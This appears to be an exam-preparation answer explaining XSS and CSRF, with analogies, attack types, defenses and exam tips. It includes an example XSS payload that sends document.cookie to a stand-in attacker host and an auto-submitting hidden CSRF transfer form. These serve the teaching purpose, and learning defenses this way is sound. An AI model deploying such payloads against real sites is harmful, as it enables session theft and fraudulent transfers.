---
id: titas-2024-q1b
title: Cross-Site Scripting (XSS) vs. Cross-Site Request Forgery (CSRF) -- Attacks & Prevention
track: ict
trackLabel: ICT & Computer
subject: cybersecurity
subjectLabel: Information Security
topic: Web Application Security (XSS & CSRF)
itemType: written
category: previous-year
examSlug: titas-gas-ae-cse-2024
examInstitute: Titas Gas
examPost: Assistant Engineer (CSE)
examYear: 2024
examDate: "2024-05-24"
examAuthority: BUET
questionOrder: 2
hasErrata: false
inMistakeVault: true
quickSummary: "1. XSS (Cross-Site Scripting) exploits a user's trust in a legitimate website: an attacker injects malicious JavaScript into a trusted site so the victim's browser executes it to steal cookies/tokens or hijack sessions (Types: Stored, Reflected, DOM-based).\n2. CSRF (Cross-Site Request Forgery) exploits a website's trust in a logged-in user's browser: an attacker tricks the victim's browser into silently sending an authenticated state-changing request (e.g., bank transfer) along with the victim's automatic session cookie.\n3. Defenses: Prevent XSS via Context-Aware Output Encoding, Input Validation, Content Security Policy (CSP), and HttpOnly/Secure cookies; prevent CSRF via Anti-CSRF Synchronizer Tokens, SameSite=Strict/Lax cookies, Double Submit Cookies, and Origin/Referer header verification."
memoryHook: "XSS is a spy sneaking forged instructions onto the bank's own bulletin board so YOU run them (exploiting your trust in the bank); CSRF is a trickster sliding a pre-filled bank check under your already-signed pen while you aren't looking (exploiting the bank's trust in your browser)!"
version: 1
tags:
  - xss
  - csrf
  - web-security
  - csp
  - samesite
  - cybersecurity
  - titas-gas
  - buet
  - written
---

## Problem Statement

Explain **Cross-Site Scripting (XSS)** and **Cross-Site Request Forgery (CSRF)** vulnerabilities in web applications, contrast how they differ, and detail the concrete techniques used to **prevent both attacks**.

## 1. The Full Real-Life Story First (Zero IT Jargon)

**Scene 1: Two Clever Scams at Your Favorite Neighborhood Bank.**
Imagine you are already logged in to your trusted online bank — wearing a valid **VIP Bank Wristband** (your browser's session cookie) that proves your identity automatically every time you walk up to the bank counter. Now watch two completely different ways a criminal tries to rob you!

**Scene 2: Scam 1 -- Sneaking Malicious Script Into the Bank's Own Notice Board (`XSS`).**
The bank website lets customers post comments on a support forum. An attacker posts a sneaky comment hiding invisible robot instructions: *"Hey reader's browser, grab the reader's VIP wristband and mail a copy to Evil.com!"*
Because the bank's site forgets to treat comments as harmless plain text, when you open the bank's own page, **your browser trusts the bank** and blindly obeys those hidden instructions — handing your secret session token straight to the attacker!

**Scene 3: Scam 2 -- Tricking Your Logged-In Browser Into Clicking an Invisible Check (`CSRF`).**
This time the bank's website has ZERO script bugs! Instead, while you stay logged into your bank in Tab 1, you open a shady "Win a Free iPhone!" website in Tab 2. That shady page secretly contains an invisible auto-submitting form aimed straight at `bank.com/transfer?to=Attacker&amount=50000`.
When your browser fires that request to `bank.com`, it **automatically attaches your VIP Bank Wristband (cookie)**! Because **the bank blindly trusts any request carrying a valid wristband**, it thinks *you* deliberately ordered the transfer and wires `50,000` to the thief!

## 2. Connecting the Story to Real IT Terms

| In the Story | Exact Web Security Term & What It Does |
|---|---|
| Hiding invisible executable instructions inside a trusted website's comment | **XSS (Cross-Site Scripting):** Injects malicious JavaScript into a trusted site; exploits the **user's trust in the site** |
| Turning `<script>` into harmless plain text (`&lt;script&gt;`) | **Context-Aware Output Encoding (Escaping):** Prevents user input from being parsed as executable HTML/JS |
| Strict whitelist saying *"only run scripts from our own server"* | **CSP (Content Security Policy) Header:** Blocks unauthorized inline & external JavaScript execution in the browser |
| Locking the VIP wristband so scripts can never touch it | **`HttpOnly` & `Secure` Cookie Flags:** Prevents JavaScript (`document.cookie`) from reading session cookies; sends only over HTTPS |
| Shady Tab 2 silently firing an authenticated transfer using your auto-sent cookie | **CSRF (Cross-Site Request Forgery):** Exploits the **server's trust in the user's authenticated browser** |
| Requiring a secret random one-time ticket printed only inside the real bank form | **Anti-CSRF Token (Synchronizer Token Pattern):** Unpredictable per-session/request secret that evil cross-site pages cannot read or guess |
| Wristband that refuses to be sent when walking in from an outside site | **`SameSite=Strict` / `SameSite=Lax` Cookie Attribute:** Instructs browsers NOT to attach session cookies on cross-site requests |

## 3. Full Technical Explanation, Proof, Walkthrough & Why / Why Not

### Part 1: Cross-Site Scripting (XSS)

**Definition:** **XSS** is an injection vulnerability where an attacker injects malicious client-side script (typically JavaScript) into a trusted web application. When a victim views the compromised page, the victim's browser executes the script with full access to the page's DOM, localStorage, and non-HttpOnly cookies.

**Three Types of XSS:**
1. **Stored (Persistent) XSS:** Malicious script is saved permanently in the server's database (e.g., forum post, user profile bio) and executes for every user who loads that page.
2. **Reflected (Non-Persistent) XSS:** Malicious script is embedded inside a crafted URL parameter (e.g., `site.com/search?q=<script>...</script>`) and immediately echoed back unescaped in the server's HTML response.
3. **DOM-Based XSS:** Client-side JavaScript unsafely writes attacker-controlled URL/input data directly into DOM sinks like `innerHTML` or `eval()`.

**Example Attack Payload:**
```html
<script>fetch('https://attacker.com/steal?c=' + document.cookie);</script>
```

**Four Core XSS Prevention Defenses:**
1. **Context-Aware Output Encoding (Primary Defense):** Escape untrusted data before rendering in HTML (`<` $\to$ `&lt;`, `>` $\to$ `&gt;`, `"` $\to$ `&quot;`, `'` $\to$ `&#x27;`), JS, CSS, or URL contexts (modern frameworks like React/Angular escape text automatically; avoid dangerous raw HTML sinks).
2. **Strict Input Validation & Sanitization:** Validate input formats/whitelists on both client and server; sanitize rich HTML using vetted libraries (e.g., DOMPurify).
3. **Content Security Policy (`CSP`):** Send HTTP header `Content-Security-Policy: default-src 'self'; script-src 'self'` to forbid inline scripts and untrusted third-party script domains.
4. **`HttpOnly` and `Secure` Cookie Attributes:** Mark session cookies `HttpOnly` (invisible to `document.cookie` even if XSS occurs) and `Secure` (transmitted only over HTTPS).

---

### Part 2: Cross-Site Request Forgery (CSRF / XSRF)

**Definition:** **CSRF** is an attack that forces an authenticated user's browser to execute unwanted state-changing actions (transferring funds, changing email/password, deleting data) on a web application where the user is currently logged in, by exploiting browsers' automatic inclusion of session cookies with every request to that origin.

**Example Attack Payload (Hosted on `evil-site.com`):**
```html
<body onload="document.forms[0].submit()">
  <form action="https://bank.example/transfer" method="POST">
    <input type="hidden" name="to" value="attacker_account">
    <input type="hidden" name="amount" value="50000">
  </form>
</body>
```

**Four Core CSRF Prevention Defenses:**
1. **Anti-CSRF Tokens (Synchronizer Token Pattern -- Gold Standard):** Server generates a cryptographically random, unpredictable token tied to the user's session and embeds it as a hidden form field or custom HTTP header (`X-CSRF-Token`). On submission, the server verifies the token matches. Because of the **Same-Origin Policy (SOP)**, `evil-site.com` cannot read the token from `bank.example`!
2. **`SameSite` Cookie Attribute:** Set `Set-Cookie: session=...; SameSite=Strict` (never sent on cross-site requests) or `SameSite=Lax` (blocks cookies on cross-site `POST` requests while allowing top-level GET link clicks).
3. **Double Submit Cookie Pattern:** Send a random CSRF value in *both* a cookie and a request header/form parameter; server verifies both values match (stateless defense).
4. **`Origin` / `Referer` Header Verification & Re-Authentication:** Verify that state-changing requests originate from the trusted domain, and require password/OTP confirmation for high-risk actions like fund transfers!

---

### Side-by-Side Comparison: XSS vs. CSRF

| Aspect | XSS (Cross-Site Scripting) | CSRF (Cross-Site Request Forgery) |
|---|---|---|
| **Trust Exploited** | **User's trust** in a legitimate website | **Website's trust** in a logged-in user's browser |
| **Where Malicious Code Runs** | Inside the **trusted website's origin** | On an **external attacker website** sending forged requests |
| **Attacker Capabilities** | **Two-way:** Can read private data, steal tokens, modify DOM, AND perform any action (can even bypass CSRF tokens!) | **One-way (Blind):** Can trigger state-changing actions, but cannot read the server's response (blocked by SOP) |
| **Primary Defense** | **Output Encoding + CSP + `HttpOnly` cookies** | **Anti-CSRF Token + `SameSite` cookies** |

### Why This Works & Why Not

- **Why `HttpOnly` alone does NOT stop XSS (and why XSS defeats CSRF tokens):** Even with `HttpOnly` protecting the session cookie from `document.cookie`, an XSS script running inside `bank.example` can simply `fetch()` the bank's HTML form, **read the secret Anti-CSRF token directly from the DOM**, and submit a completely valid forged transfer! That is why you MUST fix XSS first — XSS completely destroys CSRF defenses!
- **Why checking ONLY the `Referer` header is weak against CSRF:** Privacy proxies, corporate firewalls, or `Referrer-Policy: no-referrer` headers often strip the `Referer` header legitimately. Always rely on **Anti-CSRF Tokens + `SameSite` cookies** as primary defenses, with `Origin`/`Referer` as defense-in-depth!

## 4. Written Exam Blueprint & Common Traps

### Full-Marks Exam Checklist
1. **Define XSS cleanly** (malicious script injected into trusted site -> runs in victim's browser) + name its 3 types (**Stored, Reflected, DOM-based**) + 4 defenses (**Output Encoding, Input Validation, CSP, `HttpOnly`/`Secure` cookies**).
2. **Define CSRF cleanly** (forged state-changing cross-site request piggybacking on victim's automatic session cookie) + 4 defenses (**Anti-CSRF Tokens, `SameSite` cookies, Double Submit Cookies, `Origin`/`Referer` check**).
3. **Include a crisp 3-row XSS vs. CSRF comparison** (trust exploited, directionality, primary defense) — BUET examiners love clear architectural contrast!

### High-Yield Exam Traps
1. **Mixing Up XSS Defenses and CSRF Defenses:**
   - **XSS** $\to$ **Output Encoding + CSP + `HttpOnly`**
   - **CSRF** $\to$ **Anti-CSRF Token + `SameSite` Cookie**
   *(An Anti-CSRF token does NOT stop XSS, and `HttpOnly` does NOT stop CSRF!)*
2. **Thinking `POST` Alone Prevents CSRF:** **False!** As shown in the auto-submitting hidden `<form method="POST">` above, attackers easily forge cross-site `POST` requests!
3. **Using Input Validation Alone for XSS:** Validating input is helpful defense-in-depth, but **Context-Aware Output Encoding** is the true primary defense against XSS!
